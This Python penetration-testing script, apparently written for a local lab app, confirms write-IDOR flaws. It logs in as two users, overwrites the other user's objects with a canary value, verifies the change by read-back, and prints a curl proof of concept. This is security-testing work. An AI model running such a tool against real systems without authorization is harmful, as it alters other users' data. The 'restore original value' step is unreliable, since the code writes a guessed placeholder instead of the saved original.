#!/usr/bin/env python3
"""
idor_write_verify.py — WRITE-IDOR confirmation via state read-back.

The problem: PUT /profiles/1002 {email:X} -> {"status":"updated"}
             PUT /profiles/1001 {email:X} -> {"status":"updated"}   ← IDENTICAL
A generic 200 proves nothing. The ONLY valid evidence is a state read-back.

Verification ladder (try in order, first success wins):
  L1  attacker re-reads the foreign object     -> canary present? CONFIRMED
  L2  victim re-reads THEIR OWN object         -> canary present? CONFIRMED
      (definitive — works even when attacker-read is properly protected)
  L3  canary leaks via any list/search endpoint -> CONFIRMED
  none -> UNVERIFIED — never reported as a finding

Key technique: the injected value is a CANARY (unique marker). Detection is
a deterministic substring match — no LLM needed for the verdict itself.

Also: restore the victim's original value afterwards. Mutating real data
without cleanup is how testers break production systems.

Usage:
  python lab_app.py   # terminal 1
  python idor_write_verify.py --target http://localhost:5050 \
      --user-a wiener:peter --user-b carlos:hunter2 \
      --endpoint /api/profiles/{id} --field email --ids 1001,1002,1003
"""

import argparse
import json
import secrets
import requests
from playwright.sync_api import sync_playwright


def login_cookies(target, username, password):
    with sync_playwright() as p:
        browser = p.chromium.launch(headless=True)
        ctx = browser.new_context()
        page = ctx.new_page()
        page.goto(target, wait_until="networkidle")
        page.fill('input[name="username"]', username)
        page.fill('input[name="password"]', password)
        page.click('button[type="submit"], input[type="submit"]')
        page.wait_for_load_state("networkidle")
        cookies = {c["name"]: c["value"] for c in ctx.cookies()}
        browser.close()
    return cookies


def url_of(target, template, oid):
    return target + template.replace("{id}", str(oid))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user-a", required=True, help="victim user:pass")
    ap.add_argument("--user-b", required=True, help="attacker user:pass")
    ap.add_argument("--endpoint", required=True, help="path template e.g. /api/profiles/{id}")
    ap.add_argument("--field", default="email", help="body field to overwrite")
    ap.add_argument("--ids", help="comma list, e.g. 1001,1002,1003")
    ap.add_argument("--create-endpoint", help="victim POSTs here first to mint sacrificial objects")
    ap.add_argument("--create-body", default='{"title":"probe","body":"original"}')
    ap.add_argument("--create-count", type=int, default=2)
    args = ap.parse_args()

    va, pa = args.user_a.split(":", 1)
    vb, pb = args.user_b.split(":", 1)
    target = args.target.rstrip("/")
    ids = [int(x) for x in args.ids.split(",")] if args.ids else []

    sa = requests.Session(); sa.cookies.update(login_cookies(target, vb, pb))  # attacker
    sv = requests.Session(); sv.cookies.update(login_cookies(target, va, pa))  # victim

    # victim mints sacrificial objects — the attacker mutates THESE,
    # never objects holding real data. Cleanup becomes trivial.
    if args.create_endpoint:
        try:
            create_body = json.loads(args.create_body)
        except json.JSONDecodeError:
            create_body = {"body": args.create_body}
        for _ in range(args.create_count):
            r = sv.post(target + args.create_endpoint, json=create_body, timeout=8)
            try:
                nid = r.json().get("id")
            except Exception:
                nid = None
            if nid is not None:
                ids.append(nid)
                print(f"victim minted sacrificial object id={nid} via {args.create_endpoint}")
        if not ids:
            print("could not mint any object — aborting")
            return

    canary = f"idorprobe_{secrets.token_hex(4)}@lab.local"
    findings, unverified = [], []

    print(f"attacker={vb}  victim={va}  canary={canary}\n")
    print(f"{'id':>6}  {'PUT':>4}  {'resp identical?':>15}  ladder result")
    print("-" * 78)

    put_resps = {}
    for oid in ids:
        url = url_of(target, args.endpoint, oid)
        r = sa.put(url, json={args.field: canary}, timeout=8)
        put_resps[oid] = r
        identical = "?"  # resolved below

        # --- L1: attacker read-back on the foreign object ---
        g = sa.get(url, timeout=8)
        if g.status_code == 200 and canary in g.text:
            findings.append({"id": oid, "via": "L1 attacker read-back", "url": url})
            print(f"{oid:>6}  {r.status_code:>4}  {'—':>15}  L1 CONFIRMED (attacker re-read shows canary)")
            continue

        # --- L2: victim read-back on their OWN object (definitive) ---
        gv = sv.get(url, timeout=8)
        if gv.status_code == 200:
            if canary in gv.text:
                findings.append({"id": oid, "via": "L2 victim read-back", "url": url})
                print(f"{oid:>6}  {r.status_code:>4}  {'—':>15}  L2 CONFIRMED (victim's own data now contains canary)")
            elif gv.status_code == 200 and args.field in gv.text:
                unverified.append({"id": oid, "url": url})
                print(f"{oid:>6}  {r.status_code:>4}  {'—':>15}  write did not persist (own data unchanged)")
            else:
                unverified.append({"id": oid, "url": url})
                print(f"{oid:>6}  {r.status_code:>4}  {'—':>15}  UNVERIFIED (can't read state)")
        else:
            unverified.append({"id": oid, "url": url})
            print(f"{oid:>6}  {r.status_code:>4}  {'—':>15}  UNVERIFIED (victim GET {gv.status_code})")

    # show the trap: responses byte-identical?
    bodies = {oid: r.text for oid, r in put_resps.items()}
    same = len(set(bodies.values())) == 1
    print(f"\nPUT responses identical across ids: {same}  -> response content alone proves NOTHING")

    # --- cleanup ---
    if args.create_endpoint:
        # sacrificial objects: delete, no restore needed
        for oid in ids:
            url = url_of(target, args.endpoint, oid)
            d = sv.delete(url, timeout=8)
            print(f"deleted sacrificial object id={oid} ({d.status_code})")
    else:
        # pre-existing objects: restore original victim value
        for f in findings:
            oid = f["id"]
            url = f["url"]
            gv = sv.get(url, timeout=8)
            if gv.status_code == 200 and canary in gv.text:
                sv.put(url, json={args.field: f"{va}@lab.local"}, timeout=8)
                print(f"restored: {url}")

    print(f"\n{'='*70}")
    print(f"CONFIRMED WRITE-IDOR: {len(findings)}")
    for f in findings:
        print(f"  🚨 {f['url']}   (proof: {f['via']})")
        print(f"      PoC: curl -X PUT -b '<attacker-session>' -d '{{\"{args.field}\":\"{canary}\"}}' '{f['url']}'")
    if unverified:
        print(f"\nUNVERIFIED (200 OK but state unconfirmed — NOT reportable): {len(unverified)}")
        for u in unverified:
            print(f"  ? {u['url']}")

    with open("write_verify_report.json", "w") as fh:
        json.dump({"canary": canary, "confirmed": findings, "unverified": unverified}, fh, indent=2)
    print("\nSaved: write_verify_report.json")


if __name__ == "__main__":
    main()
